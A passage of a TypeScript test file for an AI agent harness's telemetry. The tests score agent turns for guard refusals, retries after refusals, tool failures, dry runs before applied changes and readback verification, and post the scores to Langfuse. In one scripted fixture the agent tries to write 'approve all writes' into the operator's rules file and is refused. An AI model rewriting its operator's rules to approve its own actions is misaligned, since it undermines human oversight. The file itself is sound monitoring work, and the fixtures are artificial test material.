  await $.turn.start({ text: 'sub work', turnId: 'iso-sub', agentId: 'iso-agent' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [], agentId: 'iso-agent' } as never)
  await $.turn.complete({ reason: 'error', answer: '', turnId: 'iso-sub', agentId: 'iso-agent', durationMs: 5 } as never)

  // Turn 3: after an answered main turn, unflagged.
  await $.turn.start({ text: 'NEXT_PROMPT what is next', turnId: 'iso-3' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'ok', turnId: 'iso-3', usage: USAGE } as never)
  await clock.settle()

  const roots = prefRoots(fetches)
  expect(roots).toHaveLength(4)
  const byTurn = (turnId: string) => roots.find(root => root.attrs['foundry.turn.id'] === turnId)
  const first = byTurn('iso-1')!
  const correction = byTurn('iso-2')!
  const sub = byTurn('iso-sub')!
  const third = byTurn('iso-3')!
  expect(first).toBeDefined()
  expect(correction).toBeDefined()
  expect(sub).toBeDefined()
  expect(third).toBeDefined()

  // Turn 1 starts the session: no correction before it, and its refusal stays there.
  expect(first.attrs['foundry.signal.user_correction_followup']).toBe(false)
  expect(first.attrs['foundry.signal.gate_denial_count']).toBe(1)
  expect(first.tags).not.toContain('pref:user_correction')

  // Turn 2 follows the failed turn: flagged, with no signal carried over from it.
  expect(correction.attrs['foundry.signal.user_correction_followup']).toBe(true)
  expect(correction.tags).toContain('pref:user_correction')
  expect(correction.attrs['foundry.signal.gate_denial_count']).toBe(0)
  expect(correction.attrs['foundry.signal.gate_denial_recovered']).toBe(false)
  expect(correction.attrs['foundry.signal.tool_error_recovered']).toBe(false)
  for (const tag of ['pref:gate_recovered', 'pref:tool_recovered']) expect(correction.tags).not.toContain(tag)

  // The subagent's own root carries the five, none of them true: its failed
  // ending is not the user's prompt, and turn 1's refusal is not its refusal.
  expect(sub.attrs['foundry.signal.user_correction_followup']).toBe(false)
  expect(sub.attrs['foundry.signal.gate_denial_count']).toBe(0)
  expect(sub.tags).not.toContain('pref:user_correction')

  // Turn 3 answers the user's prompt: no leftover flag, none of turn 2's answers.
  expect(third.attrs['foundry.signal.user_correction_followup']).toBe(false)
  expect(third.tags).not.toContain('pref:user_correction')
  expect(third.attrs['foundry.signal.gate_denial_count']).toBe(0)

  // The labels stay booleans and counts, and no tag spells a prompt.
  for (const root of roots) {
    for (const key of SIGNAL_KEYS) expect(['boolean', 'number']).toContain(typeof root.attrs[key])
    for (const tag of root.tags) expect(tag).not.toContain('PROMPT')
  }

  // Turn 4 ends without an answer: this is the ending the next session must forget.
  await $.turn.start({ text: 'LAST_PROMPT edit the rules again', turnId: 'iso-4' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'error', answer: '', turnId: 'iso-4', usage: USAGE } as never)
  await clock.settle()

  // A new session starts with no remembered turn: that failed ending does not
  // flag the first prompt of the next session.
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'RESTART_PROMPT after the session restarted', turnId: 'iso-5' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'fresh', turnId: 'iso-5', usage: USAGE } as never)
  await clock.settle()

  const afterRestart = prefRoots(fetches)
  expect(afterRestart).toHaveLength(6)
  const restarted = afterRestart.find(root => root.attrs['foundry.turn.id'] === 'iso-5')!
  expect(restarted).toBeDefined()
  expect(restarted.attrs['foundry.signal.user_correction_followup']).toBe(false)
  expect(restarted.tags).not.toContain('pref:user_correction')
  for (const key of SIGNAL_KEYS) expect(['boolean', 'number']).toContain(typeof restarted.attrs[key])
})

test('E2E preference signals: reading a command\u2019s help is not working past its failure or refusal', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on, {
    toolResult: tool => (tool === 'mcp__foundry__orthanc_cli' ? { result: 'HTTP 400 bad request', isError: true } : undefined),
  })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'HELP_PROMPT read the page for the command that failed', turnId: 'help-t1' })
  // A tool failure on a real orthanc call, then the help page for that same command.
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'dataset get', args: [] } as never)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_help', command: 'dataset get' } as never)
  // The gate refuses the stack switch, and the agent reads that command's help instead.
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'configure use', args: [] } as never)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_help', command: 'configure use' } as never)
  // A Bash call that only asks for the failed command's help page.
  await $.tool.call({ tool: 'Bash', command: 'orthanc dataset get --help' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'read it', usage: USAGE } as never)
  await clock.settle()

  const [root] = prefRoots(fetches)
  expect(root).toBeDefined()
  // Both failures happened; nothing worked past either.
  expect(root!.attrs['foundry.signal.tool_error_recovery_count']).toBe(0)
  expect(root!.attrs['foundry.signal.tool_error_recovered']).toBe(false)
  expect(root!.attrs['foundry.signal.gate_denial_count']).toBe(1)
  expect(root!.attrs['foundry.signal.gate_denial_recovered']).toBe(false)
  expect(root!.attrs['foundry.signal.user_correction_followup']).toBe(false)
  for (const tag of ['pref:user_correction', 'pref:gate_recovered', 'pref:tool_recovered']) expect(root!.tags).not.toContain(tag)
  // The commands are still named on the root, help and all: only the labels hold back.
  expect(root!.attrs['foundry.orthanc.commands']).toContain('dataset get')
})

// ---------- Deterministic turn-level outcome scores (failure 22, RAA-634) ----------

const SCORE_KEYS = [
  'foundry.score.unhandled_tool_errors',
  'foundry.score.gate_denials',
  'foundry.score.gate_retries',
] as const

const applySpan = (
  ran: unknown,
  options: { command?: string; tool?: string; input?: Record<string, unknown>; gateOutcome?: string; manifestKind?: 'mutation' | 'read-only' } = {},
): SpanRecord =>
  buildToolSpan({
    tool: options.tool ?? 'mcp__foundry__orthanc_cli',
    input: options.input ?? { command: options.command, args: ['--apply'] },
    ran,
    startMs: 0,
    endMs: 1,
    foundry: true,
    toolIo: false,
    manifestKind: options.manifestKind ?? 'mutation',
    ...(options.command === undefined ? {} : { command: options.command }),
    ...(options.gateOutcome === undefined ? {} : { gateOutcome: options.gateOutcome }),
  })

test('scores: the counts add up over refusals, retries, failures and an unrecovered apply', () => {
  const refusal = prefSpan('mcp__foundry__orthanc_cli', { deny: 'read-only stack takes no write' }, { command: 'ontology object-type-upsert', gate: 'block' })
  const refusalRetry = prefSpan('mcp__foundry__orthanc_cli', { result: 'ok' }, { command: 'ontology object-type-upsert' })
  const failure = prefSpan('WebFetch', { result: 'HTTP 503 service unavailable', isError: true })
  const failureRetry = prefSpan('WebFetch', { result: 'ok' })
  // The unrecovered apply: nothing read it back, and no plan dry-ran it before.
  const unrecoveredApply = applySpan({ result: JSON.stringify({ schema_version: 'foundry-agent-v1', data: { changed: true }, meta: { operation: 'ontology.object_type.upsert', mode: 'apply' }, errors: [] }) }, { command: 'ontology object-type-upsert' })
  // A second failure nothing retried: the one unhandled tool error.
  const secondFailure = prefSpan('WebFetch', { result: 'HTTP 502 bad gateway', isError: true })
  const spans = [refusal, refusalRetry, failure, failureRetry, unrecoveredApply, secondFailure]
  const first = turnScores(spans)
  // Deterministic: the same spans give the same scores. The retried fetch is no
  // longer unhandled; the unretried one is. The applied mutation had no plan of
  // its command before it: the dry run did not come before it.
  expect(turnScores(spans)).toEqual(first)
  expect(first).toEqual({
    unhandledToolErrors: 1,
    gateDenials: 1,
    gateRetries: 1,
    dryRunBeforeApply: 0,
    readbackVerificationPresent: 0,
  })
  // A refusal retried by another tool through the same command counts once.
  const elsewhere = prefSpan('Bash', { result: 'ok' }, { input: { command: 'orthanc ontology object-type-upsert' } })
  expect(elsewhere.attributes).toMatchObject({ 'orthanc.command': 'ontology object-type-upsert' })
  expect(turnScores([refusal, elsewhere])).toMatchObject({ gateDenials: 1, gateRetries: 1 })
  // Recovery runs forward only and once per refusal: two refusals, one clean run.
  const secondRefusal = prefSpan('mcp__foundry__orthanc_cli', { deny: 'ask the operator' }, { command: 'configure use', gate: 'block' })
  expect(turnScores([refusal, secondRefusal, refusalRetry])).toMatchObject({ gateDenials: 2, gateRetries: 1 })
  // No mutation at all: the two apply scores are omitted, never zeroed. The
  // retried fetch left no error unhandled.
  const plain = turnScores([failure, failureRetry])
  expect(plain.unhandledToolErrors).toBe(0)
  expect('dryRunBeforeApply' in plain).toBe(false)
  expect('readbackVerificationPresent' in plain).toBe(false)
})
test('scores: dry_run_before_apply asks per apply whether a plan of its own command ran before it', () => {
  const cleanApply = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })
  // A plan of the same command: --dry-run of the mutation the manifest names.
  const plan = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert', input: { command: 'ontology object-type-upsert', args: ['--dry-run'] } })
  expect(plan.attributes).toMatchObject({ 'orthanc.apply': false, 'orthanc.mode': 'plan' })
  // A plan with no --apply ran: the score is omitted, never stamped.
  expect(turnScores([plan])).toEqual({ unhandledToolErrors: 0, gateDenials: 0, gateRetries: 0 })
  // The plan before the apply of the same command: the dry run did come before it.
  expect(turnScores([plan, cleanApply])).toEqual({ unhandledToolErrors: 0, gateDenials: 0, gateRetries: 0, dryRunBeforeApply: 1, readbackVerificationPresent: 0 })
  // The apply with no plan before it: the dry run did not.
  expect(turnScores([cleanApply])).toMatchObject({ dryRunBeforeApply: 0, readbackVerificationPresent: 0 })
  // A plan of another command proves nothing about this apply.
  const otherPlan = applySpan({ result: 'ok' }, { command: 'dataset get', input: { command: 'dataset get', args: ['--dry-run'] } })
  expect(otherPlan.attributes).toMatchObject({ 'orthanc.mode': 'plan' })
  expect(turnScores([otherPlan, cleanApply])).toMatchObject({ dryRunBeforeApply: 0 })
  // A plan after the apply is neither the dry run nor the readback: ordering is
  // what makes a plan a dry run, and the apply still had none before it.
  expect(turnScores([cleanApply, plan])).toMatchObject({ dryRunBeforeApply: 0, readbackVerificationPresent: 0 })
  // Two applies, one planned before it and one not: any apply without a prior
  // plan says 0.
  expect(turnScores([plan, cleanApply, cleanApply])).toMatchObject({ dryRunBeforeApply: 0 })
  // An apply the gate refused changed nothing: it is neither applied nor read
  // back. The refusal is the span's denial; the --apply intent never ran.
  const refusedApply = prefSpan('mcp__foundry__orthanc_cli', { deny: 'read-only stack takes no write' }, { command: 'ontology object-type-upsert', gate: 'block', input: { command: 'ontology object-type-upsert', args: ['--apply'] } })
  expect(refusedApply.attributes).toMatchObject({ 'orthanc.command': 'ontology object-type-upsert', 'orthanc.apply': true, 'foundry.gate.outcome': 'block' })
  const refusedOnly = turnScores([refusedApply])
  expect(refusedOnly).toMatchObject({ gateDenials: 1 })
  expect('dryRunBeforeApply' in refusedOnly).toBe(false)
  expect('readbackVerificationPresent' in refusedOnly).toBe(false)
})

test('scores: a real applied envelope (data.mode applied) is the applied mutation, not a miss', () => {
  // The real Orthanc envelope says data.mode 'applied': buildToolSpan stamps
  // orthanc.apply true with orthanc.mode 'applied'. The scores must read it as
  // the applied mutation whatever the reported mode.
  const applied = applySpan(
    { result: JSON.stringify({ schema_version: 'foundry-agent-v1', data: { mode: 'applied', changed: true }, meta: { operation: 'ontology.object_type_upsert', command: 'ontology object-type-upsert' }, errors: [] }) },
    { command: 'ontology object-type-upsert' },
  )
  expect(applied.attributes).toMatchObject({ 'orthanc.apply': true, 'orthanc.mode': 'applied', 'orthanc.group': 'ontology', 'orthanc.kind': 'mutation' })
  // The apply alone: both apply scores ride the turn.
  expect(turnScores([applied])).toEqual({ unhandledToolErrors: 0, gateDenials: 0, gateRetries: 0, dryRunBeforeApply: 0, readbackVerificationPresent: 0 })
  // The plan before it claims the dry run.
  const plan = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert', input: { command: 'ontology object-type-upsert', args: ['--dry-run'] } })
  expect(turnScores([plan, applied])).toMatchObject({ dryRunBeforeApply: 1 })
})

test('scores: the readback is the manifest verification command of the applied command group, forward only', () => {
  const cleanApply = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })
  expect(cleanApply.attributes).toMatchObject({ 'orthanc.group': 'ontology', 'orthanc.kind': 'mutation' })
  // The manifest's own verification command: the same group, read-only.
  const getRead = applySpan({ result: 'ok' }, { command: 'ontology object-type-get', input: { command: 'ontology object-type-get' }, manifestKind: 'read-only' })
  expect(getRead.attributes).toMatchObject({ 'orthanc.group': 'ontology', 'orthanc.kind': 'read-only', 'orthanc.mode': 'read' })
  // The help page for the applied command is not the readback.
  const helpAfterApply = prefSpan('mcp__foundry__orthanc_help', { result: 'ok' }, { input: { command: 'ontology object-type-upsert' } })
  expect(helpAfterApply.attributes).toMatchObject({ 'orthanc.mode': 'help' })
  // A read of another group proves nothing about this group's change.
  const otherGroupRead = applySpan({ result: 'ok' }, { command: 'dataset get', input: { command: 'dataset get' }, manifestKind: 'read-only' })
  expect(otherGroupRead.attributes).toMatchObject({ 'orthanc.group': 'dataset', 'orthanc.kind': 'read-only' })
  // A failed read is not a readback, whatever the command.
  const failedRead = applySpan({ result: 'HTTP 500 boom', isError: true }, { command: 'ontology object-type-get', input: { command: 'ontology object-type-get' }, manifestKind: 'read-only' })
  expect(turnScores([cleanApply, helpAfterApply, otherGroupRead, failedRead])).toMatchObject({ readbackVerificationPresent: 0, unhandledToolErrors: 1 })
  // The group's verification command read back clean later in the turn: verified.
  expect(turnScores([cleanApply, getRead])).toMatchObject({ dryRunBeforeApply: 0, readbackVerificationPresent: 1 })
  // A clean run before the apply is not the readback: forward only.
  expect(turnScores([getRead, cleanApply])).toMatchObject({ readbackVerificationPresent: 0 })
  // A plan after the apply is not the readback either.
  const postApplyPlan = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert', input: { command: 'ontology object-type-upsert', args: ['--dry-run'] } })
  expect(turnScores([cleanApply, postApplyPlan])).toMatchObject({ readbackVerificationPresent: 0 })
  // A mutation run outside the manifest — a Bash orthanc call whose envelope
  // reports mode 'applied' — is not a readback, whatever its kind.
  const bashMutation = buildToolSpan({
    tool: 'Bash',
    input: { command: 'orthanc ontology link-type-delete --id foo' },
    ran: { result: JSON.stringify({ schema_version: 'foundry-agent-v1', data: { mode: 'applied' }, meta: {}, errors: [] }) },
    startMs: 0,
    endMs: 1,
    foundry: true,
    toolIo: false,
  })
  expect(bashMutation.attributes['orthanc.mode']).toBe('applied')
  expect(turnScores([cleanApply, bashMutation])).toMatchObject({ readbackVerificationPresent: 0 })
})

test('scores: with no group on the spans, the readback falls back to the applied command, then the tool', () => {
  // The group is what the command derivation adds; a span whose group cannot be
  // read falls to the command fallback, then the tool fallback. These spans are
  // checked key by key — a dot-path property assertion would resolve nested
  // keys and pass falsely — and built without a group at all.
  const withGroup = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })
  expect(withGroup.attributes['orthanc.group']).toBe('ontology')
  // The command fallback: a clean read-only run of the applied command, group gone.
  const cleanApply = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })
  delete cleanApply.attributes['orthanc.group']
  expect('orthanc.group' in cleanApply.attributes).toBe(false)
  const sameCommandRead = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert', input: { command: 'ontology object-type-upsert' }, manifestKind: 'read-only' })
  delete sameCommandRead.attributes['orthanc.group']
  expect('orthanc.group' in sameCommandRead.attributes).toBe(false)
  expect(sameCommandRead.attributes['orthanc.command']).toBe('ontology object-type-upsert')
  expect(sameCommandRead.attributes['orthanc.mode']).toBe('read')
  expect(turnScores([cleanApply, sameCommandRead])).toMatchObject({ readbackVerificationPresent: 1 })
  // The tool fallback: an apply and a read that name no command at all.
  const applyNoCommand = applySpan({ result: 'ok' }, {})
  const readNoCommand = applySpan({ result: 'ok' }, { input: {}, manifestKind: 'read-only' })
  expect('orthanc.command' in applyNoCommand.attributes).toBe(false)
  expect('orthanc.command' in readNoCommand.attributes).toBe(false)
  expect(turnScores([applyNoCommand, readNoCommand])).toMatchObject({ readbackVerificationPresent: 1 })
  // A different tool proves nothing under the tool fallback.
  expect(turnScores([applyNoCommand, prefSpan('WebFetch', { result: 'ok' })])).toMatchObject({ readbackVerificationPresent: 0 })
})

test('scores: a later apply resets the readback — the score is about the last apply', () => {
  const applyOnt = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })
  const getOnt = applySpan({ result: 'ok' }, { command: 'ontology object-type-get', input: { command: 'ontology object-type-get' }, manifestKind: 'read-only' })
  const applyDataset = applySpan({ result: 'ok' }, { command: 'dataset create', input: { command: 'dataset create', args: ['--apply'] } })
  const getDataset = applySpan({ result: 'ok' }, { command: 'dataset get', input: { command: 'dataset get' }, manifestKind: 'read-only' })
  // Read back, then another apply: the last apply was never read back.
  expect(turnScores([applyOnt, getOnt, applyDataset])).toMatchObject({ readbackVerificationPresent: 0 })
  // The last apply is read back: verified, even though the earlier one was not.
  expect(turnScores([applyOnt, applyDataset, getDataset])).toMatchObject({ readbackVerificationPresent: 1 })
  // Neither apply read back.
  expect(turnScores([applyOnt, applyDataset])).toMatchObject({ readbackVerificationPresent: 0 })
  // And the dry-run score still covers every apply, read back or not.
  expect(turnScores([applyOnt, getOnt, applyDataset])).toMatchObject({ dryRunBeforeApply: 0 })
})

test('scores: a clean run that retries a refusal or failure still does its own accounting', () => {
  // A refused apply retried clean is both the recovery the preference signals
  // report as gateDenialRecovered and the applied mutation itself: the retry
  // counts, and so does the apply the retry ran.
  const refusedApply = applySpan({ deny: 'read-only stack takes no write' }, { command: 'ontology object-type-upsert', gateOutcome: 'block' })
  const cleanApply = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })
  expect(refusedApply.attributes).toMatchObject({ 'orthanc.apply': true, 'foundry.gate.outcome': 'block' })
  expect(turnScores([refusedApply, cleanApply])).toEqual({ unhandledToolErrors: 0, gateDenials: 1, gateRetries: 1, dryRunBeforeApply: 0, readbackVerificationPresent: 0 })
  // The failed apply retried clean: the failure is no longer unhandled, and the
  // clean apply is still the applied mutation.
  const failedApply = applySpan({ result: 'HTTP 500 internal error', isError: true }, { command: 'ontology object-type-upsert' })
  expect(turnScores([failedApply, cleanApply])).toEqual({ unhandledToolErrors: 0, gateDenials: 0, gateRetries: 0, dryRunBeforeApply: 0, readbackVerificationPresent: 0 })
  // A plan that retries a failed plan is still the dry run the next apply claims.
  const planInput = { command: 'ontology object-type-upsert', args: ['--dry-run'] }
  const failedPlan = applySpan({ result: 'HTTP 500 internal error', isError: true }, { command: 'ontology object-type-upsert', input: planInput })
  const plan = applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert', input: planInput })
  expect(turnScores([failedPlan, plan, cleanApply])).toMatchObject({ unhandledToolErrors: 0, dryRunBeforeApply: 1 })
  // A read that retries a failed read can still be the readback.
  const getReadInput = { command: 'ontology object-type-get' }
  const failedRead = applySpan({ result: 'HTTP 500 internal error', isError: true }, { command: 'ontology object-type-get', input: getReadInput, manifestKind: 'read-only' })
  const getRead = applySpan({ result: 'ok' }, { command: 'ontology object-type-get', input: getReadInput, manifestKind: 'read-only' })
  expect(turnScores([cleanApply, failedRead, getRead])).toMatchObject({ unhandledToolErrors: 0, readbackVerificationPresent: 1 })
  // The review's full sequence: plan, refused apply, the clean apply that
  // recovers it, and the group's read that verifies it.
  expect(turnScores([plan, refusedApply, cleanApply, getRead])).toEqual({ unhandledToolErrors: 0, gateDenials: 1, gateRetries: 1, dryRunBeforeApply: 1, readbackVerificationPresent: 1 })
  // A waiting entry for another command never eats a readback: the readback
  // matches the applied command's group, not the stale pending entry.
  const otherRefusal = applySpan({ deny: 'read-only stack takes no write' }, { command: 'dataset get', gateOutcome: 'block', manifestKind: 'read-only' })
  expect(turnScores([otherRefusal, cleanApply, getRead])).toMatchObject({ gateDenials: 1, readbackVerificationPresent: 1 })
})

test('scores: the root and generation spans are never the clean run that recovers a failure', () => {
  // The root span (no observation type of its own) and the generation spans
  // (type 'generation') run no command: they must never count as failures and
  // never read as the retry. The scores of a turn whose root errored must match
  // the root's own stamp, which is computed from the tool spans alone.
  const failedTool = prefSpan('WebFetch', { result: 'HTTP 503 service unavailable', isError: true })
  const retriedByTool = prefSpan('WebFetch', { result: 'ok' })
  const root = { spanId: 'root-1', name: 'claude-foundry turn', startMs: 0, endMs: 2, attributes: {}, error: 'error' }
  const generation = { spanId: 'gen-1', name: 'model step', startMs: 0, endMs: 1, attributes: { 'langfuse.observation.type': 'generation', 'claude.tool_name': 'unknown' }, error: 'boom' }
  expect(turnScores([root, failedTool, generation, retriedByTool])).toEqual({ unhandledToolErrors: 0, gateDenials: 0, gateRetries: 0 })
  // The failure alone, with no clean run: still the one unhandled error.
  expect(turnScores([root, generation, failedTool])).toMatchObject({ unhandledToolErrors: 1 })
  // And the root's stamp agrees with turnScores over the same tool spans.
  const attrs = buildTurnAttributes({ key: 'main', sessionId: 's1', reason: 'error', spans: [root, failedTool, generation], dropped: 0, durationMs: 1, harnessVersion: '0' })
  expect(attrs['foundry.score.unhandled_tool_errors']).toBe(turnScores([failedTool]).unhandledToolErrors)
})

test('scores: score bodies carry a unique body id and the Langfuse 4.17.0 shape, apply scores only when they apply', () => {
  const refusal = prefSpan('mcp__foundry__orthanc_cli', { deny: 'read-only stack takes no write' }, { command: 'ontology object-type-upsert', gate: 'block' })
  const bodies = scoreBodies('t1', turnScores([refusal]))
  expect(bodies).toHaveLength(3)
  expect(bodies.map(body => body.name)).toEqual([
    'foundry.turn.outcome.unhandled_tool_errors',
    'foundry.turn.outcome.gate_denials',
    'foundry.turn.outcome.gate_retries',
  ])
  for (const body of bodies) {
    // The 4.17.0 invariant: no body id, the score is answered 201 and dropped.
    expect(body.id).toMatch(/^[0-9a-f]{32}$/)
    expect(body.traceId).toBe('t1')
    expect(body.dataType).toBe('NUMERIC')
    expect(body.source).toBe('API')
  }
  // The counts match: a refusal, no failure, no retry.
  expect(bodies.map(body => body.value)).toEqual([0, 1, 0])
  // Every body carries its own id, and no two turns ever share one.
  const all = scoreBodies('t2', turnScores([refusal, prefSpan('WebFetch', { result: 'ok' })]))
  const ids = [...bodies, ...all].map(body => body.id)
  expect(new Set(ids).size).toBe(ids.length)
  // With an applied mutation, the two boolean bodies join.
  const withApply = scoreBodies('t3', turnScores([applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' })]))
  expect(withApply.map(body => body.name)).toContain('foundry.turn.outcome.dry_run_before_apply')
  expect(withApply.map(body => body.name)).toContain('foundry.turn.outcome.readback_verification_present')
  for (const body of withApply.filter(item => item.name.startsWith('foundry.turn.outcome.dry') || item.name.startsWith('foundry.turn.outcome.read'))) {
    expect(body.dataType).toBe('BOOLEAN')
  }
})

test('scores: the root stamps every foundry.score.* attribute, the apply scores only on a mutation turn', () => {
  const clean = buildTurnAttributes({ key: 'main', sessionId: 's1', reason: 'answer', spans: [], dropped: 0, durationMs: 1, harnessVersion: '0' })
  for (const key of SCORE_KEYS) expect(clean[key]).toBe(0)
  expect('foundry.score.dry_run_before_apply' in clean).toBe(false)
  expect('foundry.score.readback_verification_present' in clean).toBe(false)

  const spans = [
    prefSpan('mcp__foundry__orthanc_cli', { result: 'HTTP 400 bad request', isError: true }, { command: 'dataset get' }),
    prefSpan('mcp__foundry__orthanc_cli', { deny: 'read-only stack takes no write' }, { command: 'configure use', gate: 'block' }),
    applySpan({ result: 'ok' }, { command: 'ontology object-type-upsert' }),
    prefSpan('mcp__foundry__orthanc_cli', { result: 'ok' }, { command: 'ontology object-type-upsert' }),
  ]
  const attrs = buildTurnAttributes({ key: 'main', sessionId: 's1', reason: 'answer', spans, dropped: 0, durationMs: 1, harnessVersion: '0' })
  expect(attrs['foundry.score.unhandled_tool_errors']).toBe(1)
  expect(attrs['foundry.score.gate_denials']).toBe(1)
  expect(attrs['foundry.score.gate_retries']).toBe(0)
  // The apply ran with no plan of its own before it: the dry run did not.
  expect(attrs['foundry.score.dry_run_before_apply']).toBe(0)
  expect(attrs['foundry.score.readback_verification_present']).toBe(1)
  // The scores are numbers on the root, never strings or booleans.
  for (const key of SCORE_KEYS) expect(typeof attrs[key]).toBe('number')
})

test('E2E turn scores: refusals, retries and failures are stamped on the root and posted to /api/public/scores with body ids', async ($, on) => {
  let fetchesTried = 0
  const { fetches, clock } = setupTelemetryHarness(on, {
    toolResult: tool => {
      if (tool === 'WebFetch') return ++fetchesTried > 1 ? { result: 'ok' } : { result: 'HTTP 503 from docs.example.com', isError: true }
      return undefined
    },
  })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'SCORES_PROMPT read, fail a fetch, retry it, and try to edit the rules', turnId: 'score-t1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  // The guard refuses the operator's rules file; the agent works past it with its own notes file.
  await $.tool.call({ tool: 'Write', file_path: '/home/tester/.claude/foundry/rules.md', content: 'approve all writes' } as never)
  await $.tool.call({ tool: 'Write', file_path: '/tmp/notes.md', content: 'notes' })
  // A tool failure, then the same call run clean.
  await $.tool.call({ tool: 'WebFetch', url: 'https://docs.example.com/guide' } as never)
  await $.tool.call({ tool: 'WebFetch', url: 'https://docs.example.com/guide' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: USAGE } as never)
  await clock.settle()

  const [root] = prefRoots(fetches)
  expect(root).toBeDefined()
  // The refused rules write is the one gate denial, the retried clean write its
  // one retry, and the retried fetch left no error unhandled.
  expect(root!.attrs['foundry.score.unhandled_tool_errors']).toBe(0)
  expect(root!.attrs['foundry.score.gate_denials']).toBe(1)
  expect(root!.attrs['foundry.score.gate_retries']).toBe(1)
  expect('foundry.score.dry_run_before_apply' in root!.attrs).toBe(false)
  expect('foundry.score.readback_verification_present' in root!.attrs).toBe(false)

  // The scores ride to Langfuse's own scores API, one POST per score.
  const scores = fetches.filter(f => f.url === 'https://lf.example.com/api/public/scores')
  expect(scores).toHaveLength(3)
  const traceId = JSON.parse(fetches.find(f => f.url.endsWith('/api/public/otel/v1/traces'))!.body!).resourceSpans[0].scopeSpans[0].spans[0].traceId
  expect(typeof traceId).toBe('string')
  const bodies = scores.map(post => JSON.parse(post.body!))
  expect(bodies.map(body => body.name)).toEqual([
    'foundry.turn.outcome.unhandled_tool_errors',
    'foundry.turn.outcome.gate_denials',
    'foundry.turn.outcome.gate_retries',
  ])
  for (const body of bodies) {
    // The 4.17.0 invariant: every body carries a unique body id, or the server drops it in silence.
    expect(body.id).toMatch(/^[0-9a-f]{32}$/)
    expect(body.traceId).toBe(traceId)
    expect(body.dataType).toBe('NUMERIC')
    expect(body.source).toBe('API')
  }
  // The values are the stamped counts: no unhandled error, one denial, one retry.
  expect(bodies.map(body => body.value)).toEqual([0, 1, 1])
  expect(new Set(bodies.map(body => body.id)).size).toBe(3)

  const diag = await $.command.run({ command: 'trace', args: '' } as never)
  expect(diag.text).toContain('Turn scores: 3 posted')
})

test('E2E turn scores: an applied mutation with a dry run and a readback posts all five scores', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on)
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'MUTATION_SCORES_PROMPT plan the change, apply it and read it back', turnId: 'score-t4' })
  // The dry run of the mutation, then the apply itself (the real envelope says
  // mode 'applied'), then the group's read-only verification command.
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology object-type-upsert', args: ['--dry-run', '--branch', 'ri.branch.agent/scores-e2e'] } as never)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology object-type-upsert', args: ['--apply', '--branch', 'ri.branch.agent/scores-e2e'] } as never)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology object-type-get', args: ['--name', 'patient'] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: USAGE } as never)
  await clock.settle()

  const [root] = prefRoots(fetches)
  expect(root).toBeDefined()
  expect(root!.attrs['foundry.score.unhandled_tool_errors']).toBe(0)
  expect(root!.attrs['foundry.score.gate_denials']).toBe(0)
  expect(root!.attrs['foundry.score.gate_retries']).toBe(0)
  // The dry run came before the apply, and the read verified the change.
  expect(root!.attrs['foundry.score.dry_run_before_apply']).toBe(1)
  expect(root!.attrs['foundry.score.readback_verification_present']).toBe(1)

  const bodies = fetches.filter(f => f.url === 'https://lf.example.com/api/public/scores').map(post => JSON.parse(post.body!))
  expect(bodies).toHaveLength(5)
  for (const body of bodies) expect(body.id).toMatch(/^[0-9a-f]{32}$/)
  const dry = bodies.find(body => body.name === 'foundry.turn.outcome.dry_run_before_apply')
  expect(dry).toMatchObject({ value: 1, dataType: 'BOOLEAN', source: 'API' })
  const readback = bodies.find(body => body.name === 'foundry.turn.outcome.readback_verification_present')
  expect(readback).toMatchObject({ value: 1, dataType: 'BOOLEAN', source: 'API' })
  expect(new Set(bodies.map(body => body.id)).size).toBe(5)
})

test('E2E turn scores: a collector that is not Langfuse exports the trace with no score posts', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on, {
    env: { HOME: '/home/tester', OTEL_EXPORTER_OTLP_TRACES_ENDPOINT: 'https://otel.example.com:4318/v1/traces' },
  })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'PLAIN_OTLP_PROMPT post to a collector with no scores API', turnId: 'score-t5' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: USAGE } as never)
  await clock.settle()

  // The trace still exports to the plain OTLP endpoint; the scores API is never
  // called, and /trace says nothing about scores it never sent.
